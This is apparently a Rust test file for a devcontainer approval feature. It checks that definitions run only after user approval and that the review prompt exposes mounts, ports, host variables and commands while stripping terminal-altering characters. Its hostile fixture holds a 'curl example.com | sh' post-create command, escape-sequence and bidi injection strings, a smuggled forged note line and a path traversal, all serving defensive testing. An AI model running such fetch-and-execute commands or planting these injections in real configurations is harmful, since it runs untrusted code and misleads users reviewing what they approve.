//! Approval: nothing in a definition is used until the user approved it, and they're shown what
//! it opens up.

use super::{scratch, write};
use crate::devcontainer::approval::check;
use crate::devcontainer::{Approvals, Checked, Config, Messages, Source};
use std::path::Path;

/// A `devcontainer.json` and its Dockerfile.
type Definition = (&'static str, Option<&'static str>);

const TEMPLATE: Definition = (r#"{ "image": "template" }"#, None);
const OLD: Definition = (r#"{ "build": { "dockerfile": "Dockerfile" } }"#, Some("FROM old"));
const REFORMATTED: Definition = ("{ // why\n \"build\": { \"dockerfile\": \"Dockerfile\", }, }", Some("FROM old"));
const NEW_PROPERTY: Definition = (r#"{ "build": { "dockerfile": "Dockerfile" }, "init": true }"#, Some("FROM old"));
const NEW_DOCKERFILE: Definition = (r#"{ "build": { "dockerfile": "Dockerfile" } }"#, Some("FROM new"));

fn save(workspace: &Path, (json, dockerfile): Definition) -> Source {
    let config = workspace.join("devcontainer.json");
    write(&config, json);
    if let Some(dockerfile) = dockerfile {
        write(workspace.join("Dockerfile"), dockerfile);
    }
    Source::read(&config, workspace).unwrap()
}

#[test]
fn only_an_approved_definition_is_used() {
    // The definition approved before, the one on disk, the user's answer (`None` without a
    // terminal), whether they're asked, and the definition that's built.
    #[rustfmt::skip]
    let rows = [
        ("a new one can't run unasked",       None,      OLD,            None,        true,  None),
        ("nor when it's declined",            None,      OLD,            Some(false), true,  None),
        ("it runs once approved",             None,      OLD,            Some(true),  true,  Some(OLD)),
        ("our own template needs no asking",  None,      TEMPLATE,       None,        false, Some(TEMPLATE)),
        ("nor does an approved one",          Some(OLD), OLD,            None,        false, Some(OLD)),
        ("nor changed comments and layout",   Some(OLD), REFORMATTED,    None,        false, Some(REFORMATTED)),
        ("a change isn't used unasked",       Some(OLD), NEW_DOCKERFILE, None,        true,  Some(OLD)),
        ("nor when it's declined",            Some(OLD), NEW_DOCKERFILE, Some(false), true,  Some(OLD)),
        ("nor in devcontainer.json",          Some(OLD), NEW_PROPERTY,   Some(false), true,  Some(OLD)),
        ("it is once approved",               Some(OLD), NEW_DOCKERFILE, Some(true),  true,  Some(NEW_DOCKERFILE)),
    ];
    for (i, (rule, before, on_disk, answer, asks, built)) in rows.into_iter().enumerate() {
        let workspace = scratch(&format!("approval-{i}"));
        let approvals = Approvals::in_dir(workspace.join("approved"));
        if let Some(before) = before {
            approvals.approve(&save(&workspace, before)).unwrap();
        }
        let current = save(&workspace, on_disk);
        let mut asked = false;
        let checked = check(&approvals, &current, TEMPLATE.0, &workspace, &Messages::new(|_| {}), &mut |_| {
            asked = true;
            answer
        });
        let used = checked.ok().map(|checked| match checked {
            Checked::Unchanged | Checked::Approved => current,
            Checked::Declined(approved) | Checked::Kept(approved) => approved,
        });
        let used = used.map(|used| {
            let dockerfile = Config::from_source(&used, &workspace).unwrap().dockerfile().unwrap();
            (used.text, dockerfile.map(|d| d.text))
        });
        let built = built.map(|(json, dockerfile)| (json.to_string(), dockerfile.map(String::from)));
        assert_eq!((asked, used), (asks, built), "row {i}: {rule}");
    }
}

#[test]
fn the_review_shows_what_the_definition_opens_up() {
    let root = scratch("review");
    let outside = root.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    // With characters that erase or reorder text, or start a line, wherever a definition can put
    // them.
    let definition = serde_json::json!({
        "build": { "dockerfile": "x\u{1b}[2K/../Dockerfile", "context": "../outside" },
        "containerEnv": {
            "TOKEN": "${localEnv:LOCALAPPDATA}",
            "FORGED": "${localEnv:X\nnote: forged}",
            "KEY\u{9b}2K": "value\u{202e}",
        },
        "mounts": [{ "type": "bind", "source": outside, "target": "/outside" }],
        "forwardPorts": [5432],
        "postCreateCommand": "curl example.com | sh",
    });
    let workspace = root.join("app\u{2066}");
    write(workspace.join("devcontainer.json"), &definition.to_string());
    write(workspace.join("Dockerfile"), "FROM a\nRUN from-the-dockerfile\nRUN b \u{1b}[1A\u{1b}[2K\rRUN c");
    let source = Source::read(&workspace.join("devcontainer.json"), &workspace).unwrap();

    let approvals = Approvals::in_dir(root.join("approved"));
    let mut asked = String::new();
    let _ = check(&approvals, &source, TEMPLATE.0, &workspace, &Messages::new(|_| {}), &mut |text| {
        asked = text.to_string();
        Some(false)
    });
    let review: Vec<&str> = asked.split('\n').map(str::trim_start).collect();
    let alters_text = |c: char| {
        (c.is_control() && c != '\t')
            || matches!(c, '\u{61c}' | '\u{200e}' | '\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    };
    let altered: Vec<_> = review.iter().filter(|line| line.contains(alters_text)).collect();
    assert!(altered.is_empty(), "a terminal would hide or reorder text: {altered:#?}");
    let notes = review.iter().filter(|line| line.starts_with("note: ")).count();
    assert_eq!(notes, 4, "the variable, the mount, the port and the build context: {review:#?}");
    for shown in ["LOCALAPPDATA", "5432", "curl example.com | sh", "RUN from-the-dockerfile"] {
        assert!(review.iter().any(|line| line.contains(shown)), "{shown}: {review:#?}");
    }
    let value = std::env::var("LOCALAPPDATA").unwrap();
    assert!(!review.iter().any(|line| line.contains(&value)), "a variable's value is shown: {review:#?}");
}
